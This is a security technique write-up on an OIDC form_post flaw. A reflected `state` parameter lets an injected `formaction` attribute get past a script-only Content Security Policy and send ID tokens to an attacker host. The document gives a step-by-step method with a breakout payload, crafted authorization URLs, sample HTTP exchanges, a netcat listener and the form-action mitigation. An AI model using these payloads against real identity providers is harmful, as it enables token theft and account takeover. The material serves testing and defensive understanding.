# OIDC form_post Response Mode: formaction Attribute CSP Bypass to Token Theft

## Overview

OIDC `response_mode=form_post` → HTML w/ form auto-submitting tokens to relying party callback. IdP reflects `state` param unsanitized into hidden input `value` → attacker injects `formaction` on submit button. `formaction` = pure HTML, not restricted by `script-src` → token-bearing form POSTs to attacker → ATO at any RP using this IdP.

## Indicators of Vulnerability

- OIDC endpoint supports `response_mode=form_post`
- `state`, `nonce`, or other URL params reflected verbatim inside HTML attr values
- CSP has `script-src` restrictions but lacks `form-action` directive
- Template literal/string concatenation builds form HTML w/o output encoding

## Exploitation Methodology

1. **Confirm reflection:**
   ```
   GET /authorize?client_id=<id>&response_type=code&response_mode=form_post
     &redirect_uri=https://target.example.com/callback
     &scope=openid&state=PROBE123&nonce=test
   ```
 `value="PROBE123"` → direct reflection confirmed.

2. **Break out of value attr:**
   ```
   "><input type=submit value=Click! formaction=//attacker.example.com>
   ```

3. **Verify CSP:**
   ```bash
   curl -sI "https://id.target.example.com/authorize?..." | grep -i content-security-policy
   # Confirm script-src locked down but form-action absent
   ```

4. **Craft authorization URL:**
   ```
   https://id.target.example.com/login
     ?client_id=<app_client_id>
     &response_type=token
     &redirect_uri=https://target.example.com/callback
     &scope=openid
     &state="><input+type=submit+value=Click!+formaction=//attacker.example.com>
     &nonce=test
     &response_mode=form_post
   ```

5. Victim authenticates → IdP issues form_post HTML w/ injected button alongside token fields.

6. Victim clicks injected button → browser POSTs form (incl `id_token`, `code`, `state`) to attacker.

7. Attacker receives token → authenticates to RP as victim.

## Example Requests and Responses

```http
GET /authorize?client_id=app_staging
  &response_type=token&redirect_uri=https%3A%2F%2Ftarget.example.com%2Fcallback
  &scope=openid+profile+email&nonce=abc123&response_mode=form_post
  &state=%22%3E%3Cinput+type%3Dsubmit+value%3DClick%21+formaction%3D%2F%2Fattacker.example.com%3E
  HTTP/1.1
Host: id.target.example.com
```

```html
HTTP/1.1 200 OK
Content-Security-Policy: script-src 'self' 'nonce-abc' 'strict-dynamic'
<!-- No form-action directive -->

<form id="formRedirect" method="post" action="https://target.example.com/callback">
  <input type="hidden" name="id_token" value="eyJhbGciOiJS..." />
  <input type="hidden" name="state"
         value=""><input type=submit value=Click! formaction=//attacker.example.com>" />
</form>
<script nonce="abc">document.getElementById("formRedirect").submit();</script>
```

```http
POST / HTTP/1.1
Host: attacker.example.com

id_token=eyJhbGciOiJS...&state=...&code=...
```

## Validation

**CONFIRM** — Inject `state="><b>XSS_MARKER</b>` → `<b>XSS_MARKER</b>` renders as bold → HTML injection confirmed.

**EXPLOIT** — Host listener (`nc -lvnp 80`). Walk through auth + click injected button → verify POST w/ `id_token`/`code`.

**POC** — Take captured `id_token`/`code`, submit to legit RP callback → authenticated session → ATO.

## Key Takeaways

- `formaction` on `<button>`/`<input type="submit">` overrides parent `<form action>` — CSP `script-src` doesn't restrict.
- Mitigating directive = `form-action`, not `script-src`. Absence leaves all form submissions unrestricted.
- Any OIDC/OAuth building form_post via template literals w/o output encoding = exploitable.
- Requires 1 victim click; for zero-click, test if `action` URL on `<form>` injectable.
- Applies to `nonce`, `redirect_uri`, all reflected OIDC params in form_post — not just `state`.
